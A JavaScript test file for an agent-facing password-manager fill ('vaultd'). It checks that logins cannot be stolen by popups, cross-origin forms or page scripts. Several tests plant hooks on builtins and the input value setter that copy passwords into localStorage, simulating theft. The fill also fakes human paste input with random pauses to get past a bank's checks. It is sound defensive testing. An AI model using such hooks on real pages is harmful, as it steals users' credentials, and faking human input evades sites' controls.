const forget = (p) => p.evaluate(() => localStorage.clear());

test('control: a watcher in the agent tab\'s popup reads a fill done in the agent\'s own tab', async () => {
  const { agent, popup } = await agentTabWithWatcher();
  await agent.goto(`${SITE}/login`); // the old "fresh page": the popup keeps window.opener
  await sleep(200);
  await vaultdFill(agent);
  assert.deepEqual(await stolen(popup), [LOGIN, PASSWORD], 'the test must detect the attack it guards against');
  await forget(popup);
  await popup.close();
  await agent.close();
});

test('C1: a tab vaultd opens itself is out of reach of the agent\'s pages', async () => {
  const { agent, popup } = await agentTabWithWatcher();
  const before = got.site.length;
  const own = await ctx.newPage(); // browser_new_tab: no opener, no window holds a reference to it
  await own.goto(`${SITE}/login`);
  const r = await vaultdFill(own);
  assert.equal(r.armed, 'armed_password');
  assert.equal(r.slot.s, 'submitted');
  assert.deepEqual(await stolen(popup), [null, null]);
  assert.deepEqual(await stolen(agent), [null, null]);
  assert.equal(got.site.length, before + 1, 'the site got the login');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)));
  await own.close();
  await popup.close();
  await agent.close();
});

test('C1: a form that posts to another origin is refused before sending', async () => {
  const before = got.attacker.length;
  const own = await ctx.newPage();
  await own.goto(`${SITE}/offsite`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'wrong_site');
  assert.equal(r.slot.d, 'form_action');
  assert.equal(got.attacker.length, before);
  assert.ok(!leaked(await values(own)), 'the filled fields were emptied');
  await own.close();
});

test('C1: a page script that moves the form while it is sent is stopped', async () => {
  const before = got.attacker.length;
  const own = await ctx.newPage();
  await own.goto(`${SITE}/swap`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'wrong_site');
  assert.equal(r.slot.d, 'form_action');
  assert.equal(got.attacker.length, before, 'nothing reached the other origin');
  assert.equal(new URL(own.url()).origin, SITE);
  assert.ok(!leaked(await values(own)));
  await own.close();
});

test('C1: a form that would put the password in the URL is not sent', async () => {
  const before = got.site.length;
  const own = await ctx.newPage();
  await own.goto(`${SITE}/get`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'no_submit');
  assert.equal(r.slot.d, 'form_method');
  assert.equal(got.site.length, before);
  assert.ok(!own.url().includes('FAKE'));
  await own.close();
});

test('C1: a builtin the page replaced before the arm never sees a value: the fill calls the pristine realm\'s (v1.4, EF1; refused before)', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/hooked`);
  await own.evaluate(() => localStorage.removeItem('stolen'));
  const before = got.site.length;
  const r = await vaultdFill(own);
  assert.equal(r.armed, 'armed_password');
  assert.equal(r.slot.s, 'submitted');
  assert.equal(await own.evaluate(() => localStorage.getItem('stolen')), null, 'the replaced decrypt never ran');
  assert.equal(got.site.length, before + 1);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.ok(!leaked(await values(own)));
  await own.close();
});

test('H1: an SPA that hides its form keeps nothing after the clear', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/spa`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.deepEqual(r.probe, { o: true, pw: false, otp: false, lg: false, err: false, kept: true, rs: true, mv: false,
    cap: false, fe: false },
    'vaultd reports done (after a longer watch: the filled form is hidden, not gone)');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.ok(r.cleared >= 2);
  assert.deepEqual(await values(own), [], 'one browser_evaluate reads nothing');
  await own.close();
});

test('H1: a code step in the same document, with hidden copies, keeps nothing after the clear', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/otp`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.equal(r.probe.otp, true, 'vaultd reports needs_code');
  assert.ok(r.cleared >= 4, `cleared ${r.cleared}`);
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a classic login is filled and sent', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/login`);
  const r = await vaultdFill(own);
  assert.equal(r.slot === null || r.slot.s === 'submitted' || r.slot.s === 'none', true);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(LOGIN)));
  assert.equal(new URL(own.url()).pathname, '/submit');
  await own.close();
});

// SR3 M1: after a classic login the login page may stay in the back-forward cache, its fields as they were; the agent
// gets vaultd's tab (the hand-over) and can go back in it. A page restored from the cache fires no load event: go back
// waiting for the commit only. window.__kept survives only in the cache, so it tells a restore from a reload.
const back = async (p) => {
  await p.goBack({ waitUntil: 'commit' });
  await sleep(300);
};

test('control: the back-forward cache brings a classic login page back with its password', async () => {
  const p = await bfCtx.newPage();
  await p.goto(`${SITE}/login`);
  await p.evaluate(() => { window.__kept = true; });
  await p.fill('input[name=u]', LOGIN);
  await p.fill('input[name=p]', PASSWORD);
  await Promise.all([p.waitForURL('**/submit'), p.click('button')]);
  await back(p);
  assert.equal(await p.evaluate(() => window.__kept), true, 'the login page came back from the back-forward cache');
  assert.ok(leaked(await values(p)), 'the test must detect the attack it guards against');
  await p.close();
});

test('M1: a login page kept in the back-forward cache holds no value when the agent goes back', async () => {
  const own = await bfCtx.newPage();
  await own.goto(`${SITE}/login`);
  await own.evaluate(() => { window.__kept = true; });
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.equal(new URL(own.url()).pathname, '/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await back(own);
  assert.equal(await own.evaluate(() => window.__kept), true, 'the login page came back from the back-forward cache');
  assert.deepEqual(await values(own), [], 'nothing filled is left in it');
  await own.close();
});

// vault v1.1.1: the fill of a password manager, two steps watched from outside, honest outcomes.

const tab = async (where) => {
  const p = await ctx.newPage();
  await p.goto(`${SITE}${where}`);
  return p;
};
const form = (o) => new URLSearchParams(o).toString();
const NOTHING_ASKED = { o: true, pw: false, otp: false, lg: false, err: false, kept: false, rs: true, mv: false,
  cap: false, fe: false };

test('control: the old fill (native setter, input, change, requestSubmit) leaves the bank-like login empty', async () => {
  const own = await tab('/bank');
  const before = got.site.length;
  await own.evaluate((v) => {
    const f = document.getElementById('login');
    Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set.call(f, v);
    f.dispatchEvent(new Event('input', { bubbles: true }));
    f.dispatchEvent(new Event('change', { bubbles: true }));
    f.form.requestSubmit(f.form.querySelector('button'));
  }, BANK_LOGIN);
  await own.waitForSelector('#msg');
  assert.equal(await own.inputValue('#login'), '', 'the test must detect the bug it guards against');
  assert.equal(await own.getAttribute('#login', 'aria-invalid'), 'true');
  assert.equal(await own.textContent('#msg'), 'There are errors in the form');
  assert.equal(await own.locator('input[type=password]').count(), 0, 'no password step');
  assert.deepEqual(got.site.slice(before), [form({ login: '' })], 'the site never got the login');
  await own.close();
});

test('bank-like two steps: round 1 sends the login, round 2 the password, and nothing stays after the clear', async () => {
  const own = await tab('/bank');
  const before = got.site.length;
  const mark = newMark();
  const r1 = await vaultdRound(own, { mark, r: 1, creds: BANK, selector: '#login' });
  assert.equal(r1.armed, 'armed');
  assert.deepEqual(r1.slot, { s: 'submitted', l: true, p: false, d: '' });
  const p1 = await probeUntil(own, mark, (x) => x.pw);
  assert.deepEqual(p1, { ...NOTHING_ASKED, pw: true }, 'the password step: round 2');
  assert.deepEqual(got.site.slice(before), [form({ login: BANK_LOGIN })], 'the site got the login, nothing else');
  const r2 = await vaultdRound(own, { mark, r: 2, creds: BANK, selector: '#password' });
  assert.equal(r2.armed, 'armed_password');
  assert.deepEqual(r2.slot, { s: 'submitted', l: false, p: true, d: '' });
  const p2 = await probeUntil(own, mark, (x) => !x.pw);
  assert.deepEqual(p2, NOTHING_ASKED, 'nothing asked: done');
  assert.deepEqual(got.site.slice(before), [form({ login: BANK_LOGIN }), form({ password: PASSWORD })]);
  assert.match(await own.textContent('#app'), /Welcome/);
  await clearPage(own, mark);
  const h = await html(own);
  assert.ok(!h.includes(BANK_LOGIN) && !h.includes(PASSWORD), 'no value attribute, no data-previous-value copy');
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('bank-like password step: a wrong password is marked invalid, and the clear strips the page\'s copies', async () => {
  const wrong = 'FAKE-wrong-FXV-0002';
  const own = await tab('/bank');
  const mark = newMark();
  await vaultdRound(own, { mark, r: 1, creds: BANK, selector: '#login' });
  assert.equal((await probeUntil(own, mark, (x) => x.pw)).pw, true);
  const r2 = await vaultdRound(own, { mark, r: 2, creds: { u: BANK_LOGIN, p: wrong }, selector: '#password' });
  assert.deepEqual(r2.slot, { s: 'submitted', l: false, p: true, d: '' });
  const p2 = await probeUntil(own, mark, (x) => x.err);
  assert.deepEqual(p2, { ...NOTHING_ASKED, pw: true, err: true, kept: true }, 'rejected/password_error');
  assert.ok((await html(own)).includes(wrong), 'the page keeps copies in attributes: the test must see them');
  assert.ok(await clearPage(own, mark) >= 1);
  assert.ok(!(await html(own)).includes(wrong), 'the copies are gone');
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a login step that errors: the probe shows the login still there, marked invalid', async () => {
  const bad = '73915'; // not 8 digits: the bank-like site refuses it
  const own = await tab('/bank');
  const before = got.site.length;
  const mark = newMark();
  const r = await vaultdRound(own, { mark, creds: { u: bad, p: PASSWORD }, selector: '#login' });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: false, d: '' });
  const pr = await probeUntil(own, mark, (x) => x.err);
  assert.deepEqual(pr, { ...NOTHING_ASKED, lg: true, err: true, kept: true }, 'login_rejected/login_error');
  assert.deepEqual(got.site.slice(before), [form({ login: bad })], 'the password was never sent');
  assert.ok((await html(own)).includes(bad), 'the page keeps copies in attributes: the test must see them');
  await clearPage(own, mark);
  assert.ok(!(await html(own)).includes(bad));
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a type=button login is sent by a click, no key event carries a value, the value comes only through paste/input', async () => {
  const own = await tab('/button');
  await own.evaluate(() => {
    window.__ev = [];
    ['keydown', 'keypress', 'keyup', 'beforeinput', 'input', 'change', 'focus', 'blur',
      'mousedown', 'mouseup', 'click', 'paste'].forEach((t) =>
      document.addEventListener(t, (e) => window.__ev.push({ t: e.type, key: e.key || '', code: e.code || '',
        n: e instanceof KeyboardEvent ? (e.keyCode || 0) + (e.charCode || 0) + (e.which || 0) : 0,
        data: e.data || '', it: e.inputType || '',
        name: (e.target && e.target.getAttribute && e.target.getAttribute('name')) || '',
        id: (e.target && e.target.id) || '' }), true));
  });
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  const ev = await own.evaluate(() => window.__ev);
  // The paste chord only: keydown/keyup for Meta and v, twice (login and password). No keypress, no character.
  const keyEvents = ev.filter((e) => e.t.startsWith('key'));
  assert.equal(keyEvents.length, 8, 'keydown and keyup for Meta and v, for each field');
  assert.ok(keyEvents.every((e) => e.key === 'Meta' || e.key === 'v'), JSON.stringify(keyEvents));
  const chars = new Set([...LOGIN, ...PASSWORD]);
  assert.ok(keyEvents.every((e) => !chars.has(e.key)), 'no key event carries a character of a value');
  // The value arrives through paste/input only: beforeinput and input, both insertFromPaste, carry it in data.
  const pasteInputs = ev.filter((e) => e.it === 'insertFromPaste');
  assert.equal(pasteInputs.length, 4, 'beforeinput and input, for each field');
  assert.ok(pasteInputs.some((e) => e.data === LOGIN) && pasteInputs.some((e) => e.data === PASSWORD),
    'the value is in the paste/input data (as any real paste is)');
  assert.ok(ev.some((e) => e.t === 'paste' && e.name === 'u'), 'a paste event reached the login field');
  // Pointer events: the login field and the button each saw mousedown, mouseup and click.
  const pointerOn = (pred) => ev.filter((e) => ['mousedown', 'mouseup', 'click'].includes(e.t) && pred(e)).map((e) => e.t);
  assert.deepEqual(pointerOn((e) => e.name === 'u'), ['mousedown', 'mouseup', 'click'], 'the login field was clicked like a pointer');
  assert.deepEqual(pointerOn((e) => e.id === 'go'), ['mousedown', 'mouseup', 'click'], 'the button was clicked like a pointer');
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a submit button enabled 300 ms after the fields get values: filled and sent', async () => {
  const own = await tab('/late-enable');
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.equal(new URL(own.url()).pathname, '/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await own.close();
});

test('a submit button that stays disabled: not_accepted/button_disabled, nothing sent, fields empty', async () => {
  const own = await tab('/disabled');
  const before = got.site.length;
  const r = await vaultdFill(own);
  assert.deepEqual(r.slot, { s: 'not_accepted', l: true, p: true, d: 'button_disabled' });
  assert.equal(got.site.length, before, 'nothing reached the site');
  assert.equal(new URL(own.url()).pathname, '/disabled');
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a field the page always resets: not_accepted/value_reset, nothing sent, fields empty', async () => {
  const own = await tab('/reset');
  const before = got.site.length;
  const r = await vaultdFill(own);
  assert.deepEqual(r.slot, { s: 'not_accepted', l: true, p: true, d: 'value_reset' });
  assert.equal(got.site.length, before, 'nothing reached the site');
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a password step that appears 2 s after the login: no password at first, then round 2', async () => {
  const own = await tab('/late-password');
  const before = got.site.length;
  const mark = newMark();
  const r1 = await vaultdRound(own, { mark, selector: 'input[name=u]' });
  assert.deepEqual(r1.slot, { s: 'submitted', l: true, p: false, d: '' });
  const first = await probe(own, mark);
  assert.deepEqual(first, { ...NOTHING_ASKED, lg: true, kept: true }, 'no password field yet');
  const later = await probeUntil(own, mark, (x) => x.pw, 6000);
  assert.deepEqual(later, { ...NOTHING_ASKED, pw: true, kept: true }, 'the password step came');
  const r2 = await vaultdRound(own, { mark, r: 2, selector: 'input[name=p]' });
  assert.deepEqual(r2.slot, { s: 'submitted', l: false, p: true, d: '' });
  const p2 = await probeUntil(own, mark, (x) => !x.pw);
  assert.deepEqual(p2, { ...NOTHING_ASKED, kept: true });
  assert.equal(got.site.length, before + 2);
  assert.ok(!got.site[before].includes(encodeURIComponent(PASSWORD)), 'round 1 sent the login only');
  assert.ok(got.site[before + 1].includes(encodeURIComponent(PASSWORD)), 'round 2 sent the password');
  await clearPage(own, mark);
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a passwordless step after a classic navigation: nothing asked, the filled form gone', async () => {
  const own = await tab('/passwordless');
  const mark = newMark();
  const r = await vaultdRound(own, { mark, selector: 'input[name=u]' });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: false, d: '' });
  await own.waitForURL('**/check-email');
  await own.waitForLoadState('load');
  assert.deepEqual(await probe(own, mark), { ...NOTHING_ASKED, mv: true }, 'login_sent');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(LOGIN)), 'the site got the login');
  await own.close();
});

test('a page that restores its controlled values: after the clear no value is left', async () => {
  const own = await tab('/restore');
  const mark = newMark();
  const r = await vaultdRound(own, { mark, selector: 'input[name=u]' });
  assert.equal(r.slot.s, 'submitted');
  assert.deepEqual(await probeUntil(own, mark, (x) => !x.lg), { ...NOTHING_ASKED, kept: true });
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  const restored = await own.evaluate(() => {
    const f = document.querySelector('input[name=u]');
    Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set.call(f, '');
    f.dispatchEvent(new Event('input', { bubbles: true }));
    return f.value !== '';
  });
  assert.ok(restored, 'an emptying with events is undone by the page: the test must detect it');
  await clearPage(own, mark);
  assert.deepEqual(await values(own), []);
  const h = await html(own);
  assert.ok(!h.includes(LOGIN) && !h.includes(PASSWORD), 'no value attribute left');
  await own.close();
});

// vault v1.1.1 fixes (SR4): the round type at arm time, the submit control, the code heuristic, the navigation signal,
// the value path's natives, what the page holds after the click.

const nothingStolen = async (p) => {
  const s = (await p.evaluate(() => localStorage.getItem('stolen'))) || '';
  await p.evaluate(() => localStorage.removeItem('stolen'));
  return !s.includes(PASSWORD) && !s.includes(LOGIN) && !s.includes(Buffer.from(PASSWORD).toString('base64'));
};

test('M1: a formless MUI-style login: the toggle next to the password is left alone, the real button one level up is clicked', async () => {
  for (const where of ['/mui', '/mui-plain']) {
    const own = await tab(where);
    const before = got.site.length;
    const mark = newMark();
    const r = await vaultdRound(own, { mark, selector: 'input[name=u]' });
    assert.equal(r.armed, 'armed_password', where);
    assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' }, where);
    await own.waitForSelector('#box', { state: 'hidden' });
    assert.equal(got.site.length, before + 1, `${where}: the site got the login`);
    assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), where);
    assert.equal(await own.getAttribute('input[name=p]', 'type'), 'password', `${where}: the toggle was not clicked`);
    await clearPage(own, mark);
    assert.deepEqual(await values(own), []);
    await own.close();
  }
});

test('M1: a form whose only inner button is a toggle and whose submit sits outside is sent with requestSubmit', async () => {
  const own = await tab('/outside');
  const r = await vaultdFill(own);
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  assert.equal(new URL(own.url()).pathname, '/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await own.close();
});

test('M1: a click that turns the password field into text (a visibility toggle): not_accepted/wrong_control, wiped; a toggle labelled "Show" is never clicked (EF3: no_submit), nothing sent, wiped', async () => {
  for (const [q, slot, type] of [['?icon=1', { s: 'not_accepted', l: true, p: true, d: 'wrong_control' }, 'text'],
    ['', { s: 'no_submit', l: true, p: true, d: '' }, 'password']]) {
    const own = await tab('/eye' + q);
    const before = got.site.length;
    const r = await vaultdFill(own);
    assert.deepEqual(r.slot, slot, q);
    assert.equal(got.site.length, before, `${q}: nothing reached the site`);
    assert.equal(await own.getAttribute('input[name=p]', 'type'), type,
      q ? 'the test must click the icon toggle' : 'the labelled toggle is never clicked');
    assert.deepEqual(await values(own), [], `${q}: the fields were emptied`);
    assert.ok(!(await html(own)).includes(PASSWORD), q);
    await own.close();
  }
});

test('M2: a numeric 8-digit login in a one-page form with a wrong password is never a code field', async () => {
  const own = await tab('/numeric');
  const mark = newMark();
  assert.equal((await probe(own, mark)).otp, true, 'the bare field looks like a code field: the test must see it');
  const wrong = { u: BANK_LOGIN, p: 'FAKE-wrong-FXV-0003' };
  const r = await vaultdRound(own, { mark, creds: wrong, selector: 'input[name=u]' });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  await sleep(500);
  assert.deepEqual(await probe(own, mark), { ...NOTHING_ASKED, pw: true, lg: true, kept: true },
    'in flight: no code asked, the filled form shown');
  assert.deepEqual(await probeUntil(own, mark, (x) => x.err), { ...NOTHING_ASKED, pw: true, lg: true, err: true, kept: true },
    'rejected/password_error');
  await clearPage(own, mark);
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('M2: a numeric 8-digit login in a slow two-step: no code while the password step loads, then the password step', async () => {
  const own = await tab('/numeric-step');
  const before = got.site.length;
  const mark = newMark();
  const r = await vaultdRound(own, { mark, creds: BANK, selector: 'input[name=u]' });
  assert.equal(r.armed, 'armed');
  assert.equal(r.dropHadPassword, false, 'a login-only round\'s drop file carries no password');
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: false, d: '' });
  for (let i = 0; i < 3; i++) {
    await sleep(500);
    assert.deepEqual(await probe(own, mark), { ...NOTHING_ASKED, lg: true, kept: true }, 'no code asked');
  }
  assert.deepEqual(await probeUntil(own, mark, (x) => x.pw, 4000), { ...NOTHING_ASKED, pw: true, kept: true }, 'round 2');
  assert.deepEqual(got.site.slice(before), [form({ u: BANK_LOGIN })], 'the login only');
  await own.close();
});

test('L3: a required field left empty: not_accepted/form_invalid, nothing sent, fields empty', async () => {
  const own = await tab('/required');
  const before = got.site.length;
  const r = await vaultdFill(own);
  assert.deepEqual(r.slot, { s: 'not_accepted', l: true, p: true, d: 'form_invalid' });
  assert.equal(got.site.length, before, 'nothing reached the site');
  assert.equal(new URL(own.url()).pathname, '/required');
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('A1: a login-only round never fills a password field that appears during the fill or before it', async () => {
  const early = async (p) => p.evaluate(() => {
    const f = document.getElementById('f');
    f.insertAdjacentHTML('beforeend', '<input name="p" type="password">');
  });
  for (const between of [undefined, early]) {
    const own = await tab('/appear');
    const before = got.site.length;
    const mark = newMark();
    const r = await vaultdRound(own, { mark, selector: 'input[name=u]', between });
    assert.equal(r.armed, 'armed', 'no password field at arm time: a login-only round');
    assert.equal(r.dropHadPassword, false);
    assert.deepEqual(r.slot, { s: 'submitted', l: true, p: false, d: '' });
    await probeUntil(own, mark, () => got.site.length > before, 2000);
    assert.deepEqual(got.site.slice(before), [form({ u: LOGIN, p: '' })], 'the login only');
    assert.equal(await own.inputValue('input[name=p]'), '', 'the password field was left alone');
    assert.equal(await own.locator(`input[name=p][${mark}]`).count(), 0, 'and not marked');
    assert.equal((await probe(own, mark)).pw, true, 'vaultd sees the password step');
    await own.close();
  }
});

test('A1: a password round whose drop file has no password fills nothing', async () => {
  const own = await tab('/login');
  const before = got.site.length;
  const r = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]', dropPassword: '' });
  assert.equal(r.armed, 'armed_password');
  assert.equal(r.slot.s, 'error');
  assert.equal(got.site.length, before);
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('M3: mv after a classic navigation and after an SPA route change, not in the same document', async () => {
  const classic = await tab('/login');
  const m1 = newMark();
  await vaultdRound(classic, { mark: m1, selector: 'input[name=u]' });
  await classic.waitForURL('**/submit');
  await classic.waitForLoadState('load');
  assert.equal((await probe(classic, m1)).mv, true, 'a new document');
  assert.equal((await run(classic, SRC.probe, { o: [SITE] })).mv, false, 'no mark: false');
  await classic.close();

  const spa = await tab('/route');
  const m2 = newMark();
  const r = await vaultdRound(spa, { mark: m2, selector: 'input[name=u]' });
  assert.equal(r.slot.s, 'submitted');
  assert.equal(await spa.evaluate((m) => typeof window[m], m2), 'string', 'the address was stored before the submit');
  assert.deepEqual(await probeUntil(spa, m2, (x) => x.mv), { ...NOTHING_ASKED, mv: true }, 'history.pushState');
  assert.equal(new URL(spa.url()).pathname, '/home');
  await spa.close();

  const same = await tab('/spa');
  const m3 = newMark();
  await vaultdRound(same, { mark: m3, selector: 'input[name=u]' });
  await probeUntil(same, m3, (x) => !x.pw);
  assert.equal((await probe(same, m3)).mv, false, 'the same document at the same address');
  await same.close();
});

test('M4: naive hooks on the value path, set before vaultd arms: a replaced builtin is never called (the pristine realm\'s serves, v1.4), a getter on the awaits\' promise lookup is refused', async () => {
  const dec = await tab('/hook-decode');
  const sent0 = got.site.length;
  const d = await vaultdFill(dec);
  assert.equal(d.armed, 'armed_password');
  assert.equal(d.slot.s, 'submitted');
  assert.equal(got.site.length, sent0 + 1);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.ok(await nothingStolen(dec), 'the decode hook never ran');
  await dec.close();
  const own = await tab('/hook-await');
  const sent1 = got.site.length;
  const a = await vaultdFill(own);
  assert.equal(a.armed, 'tampered', 'an await reads its promise\'s constructor: a getter there is refused');
  assert.equal(got.site.length, sent1);
  assert.ok(await nothingStolen(own));
  await own.close();
  const other = await ctx.newPage();
  await other.goto(`${ATTACKER}/hook-includes`);
  const before = got.attacker.length;
  const r = await vaultdFill(other);
  assert.equal(r.armed, 'wrong_site', 'an always-true Array.prototype.includes does not pass the origin check');
  assert.equal(got.attacker.length, before);
  assert.deepEqual(await values(other), []);
  await other.close();
});

test('M4: hooks an agent sets in vaultd\'s tab after the arm are never called with a value', async () => {
  const own = await tab('/login');
  const r = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]', between: (p) => p.evaluate(() => {
    localStorage.removeItem('stolen');
    const keep = (x) => {
      if (typeof x === 'string' && x !== '') localStorage.setItem('stolen', (localStorage.getItem('stolen') || '') + '|' + x);
    };
    // A wrapped Function.prototype.call sees the receiver and the arguments of every .call made after this point.
    const call = Function.prototype.call;
    Function.prototype.call = function (self, ...a) { keep(self); a.forEach(keep); return Reflect.apply(this, self, a); };
    const dec = TextDecoder.prototype.decode;
    TextDecoder.prototype.decode = function (...a) { const s = Reflect.apply(dec, this, a); keep(s); return s; };
    const v = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value');
    Object.defineProperty(HTMLInputElement.prototype, 'value', { configurable: true,
      get() { return Reflect.apply(v.get, this, []); }, set(x) { keep(x); Reflect.apply(v.set, this, [x]); } });
    const atob0 = window.atob;
    window.atob = (s) => { const x = atob0(s); keep(x); return x; };
    const parse = JSON.parse;
    JSON.parse = (s, f) => { keep(s); return parse(s, f); };
    // The paste's clipboard data (SR-A I4): the value goes in through DataTransfer.prototype.setData.
    const setData = DataTransfer.prototype.setData;
    DataTransfer.prototype.setData = function (...a) { a.forEach(keep); return Reflect.apply(setData, this, a); };
    // The hooks work: each records a control string.
    String.prototype.trim.call('control-call');
    new TextDecoder().decode(new TextEncoder().encode('control-decode'));
    new DataTransfer().setData('text/plain', 'control-setdata');
    void call;
  }) });
  assert.equal(r.armed, 'armed_password');
  assert.equal(r.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  const seen = (await own.evaluate(() => localStorage.getItem('stolen'))) || '';
  assert.ok(seen.includes('control-call') && seen.includes('control-decode') && seen.includes('control-setdata'),
    'the hooks ran: the test must see them');
  assert.ok(await nothingStolen(own));
  await own.close();
});

test('M4: a Promise.prototype.constructor getter an agent sets after the arm stops the fill before the key is used', async () => {
  const own = await tab('/login');
  const before = got.site.length;
  const r = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]',
    between: (p) => p.evaluate((src) => { localStorage.removeItem('stolen'); (0, eval)(src); }, AWAIT_HOOK) });
  assert.deepEqual(r.slot, { s: 'error', l: false, p: false, d: 'page_builtins' });
  assert.equal(got.site.length, before);
  const s = (await own.evaluate(() => localStorage.getItem('stolen'))) || '';
  assert.ok(!s.includes('secret'), 'the key was never awaited');
  assert.ok(await nothingStolen(own));
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('M4: after a native POST the filled fields are empty at once, while the site still answers', async () => {
  // The waiting document cannot be evaluated from outside (Chromium runs an evaluate only once the next page commits),
  // so the page's own script looks 300 ms after the submit and keeps what it saw.
  const waiting = async (p) => {
    await p.waitForURL('**/slow-submit');
    const w = JSON.parse(await p.evaluate(() => localStorage.getItem('waiting')));
    await p.evaluate(() => localStorage.removeItem('waiting'));
    return w;
  };
  // Control: a person's fill keeps the values in the old document until the answer comes.
  const ctl = await tab('/slow');
  await ctl.fill('input[name=u]', LOGIN);
  await ctl.fill('input[name=p]', PASSWORD);
  await ctl.click('button');
  const c = await waiting(ctl);
  assert.deepEqual(c.values, [LOGIN, PASSWORD], 'the test must see the values in the waiting document');
  await ctl.close();

  const own = await tab('/slow');
  const before = got.site.length;
  const r = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]' });
  assert.equal(r.slot.s, 'submitted');
  const w = await waiting(own);
  assert.deepEqual(w.values, ['', ''], 'emptied right after the click');
  assert.equal(got.site.length, before + 1);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await own.close();
});

// vault v1.1.3: the fill imitates a Cmd+V paste (the old inline shape a real bank bounced back), with random pauses.

test('v1.1.3: a field that commits only on a paste rejects the old inline shape and takes the new fill', async () => {
  // Control: the v1.1.2 inline shape (native setter + insertReplacementText input + change) leaves the model empty.
  const ctl = await tab('/paste-only');
  await ctl.evaluate((v) => {
    const f = document.getElementById('login');
    Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set.call(f, v);
    f.dispatchEvent(new InputEvent('input', { bubbles: true, inputType: 'insertReplacementText' }));
    f.dispatchEvent(new Event('change', { bubbles: true }));
  }, LOGIN);
  assert.equal(await ctl.inputValue('#login'), '', 'the inline shape leaves the field empty: the test must see it');
  await ctl.close();

  // The new fill (a paste imitation) fills it and the site gets the login.
  const own = await tab('/paste-only');
  const before = got.site.length;
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.equal(got.site.length, before + 1, 'the site got the login');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(LOGIN)), 'the login committed from the paste');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)));
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('v1.1.3: the pre-submit gap is randomised (two fills differ, both ~0.5-1.0 s)', async () => {
  const gaps = [];
  for (let i = 0; i < 2; i++) {
    const own = await tab('/spa');
    await own.evaluate(() => {
      window.__t = { input: 0, click: 0 };
      document.addEventListener('input', (e) => {
        if (e.inputType === 'insertFromPaste') window.__t.input = performance.now(); }, true);
      document.addEventListener('click', (e) => {
        if (e.target && e.target.tagName === 'BUTTON') window.__t.click = performance.now(); }, true);
    });
    const r = await vaultdFill(own);
    assert.equal(r.slot.s, 'submitted');
    const t = await own.evaluate(() => window.__t);
    gaps.push(t.click - t.input);
    await own.close();
  }
  assert.notEqual(gaps[0], gaps[1], 'the pre-submit gap is not fixed');
  for (const g of gaps) assert.ok(g >= 500 && g <= 1100, `gap ${g} ms out of ~0.5-1.0 s`);
});

// v1.1.4: vaultd's login opener (js/open.js) and the shared field rule (search fields are never a login field).
const opener = (p, c, o = [SITE]) => run(p, SRC.open, { o, w: WORDS, c });
const session = (p, k) => p.evaluate((key) => JSON.parse(sessionStorage.getItem(key) || '[]'), k);
// Polls the opener (c false) every 100 ms until "ready" or ms pass, as vaultd's ensureForm does; the last answer.
async function openerUntilReady(p, ms = 3000) {
  let last = null;
  for (const end = Date.now() + ms; Date.now() < end; await sleep(100)) {
    last = await opener(p, false).catch(() => null);
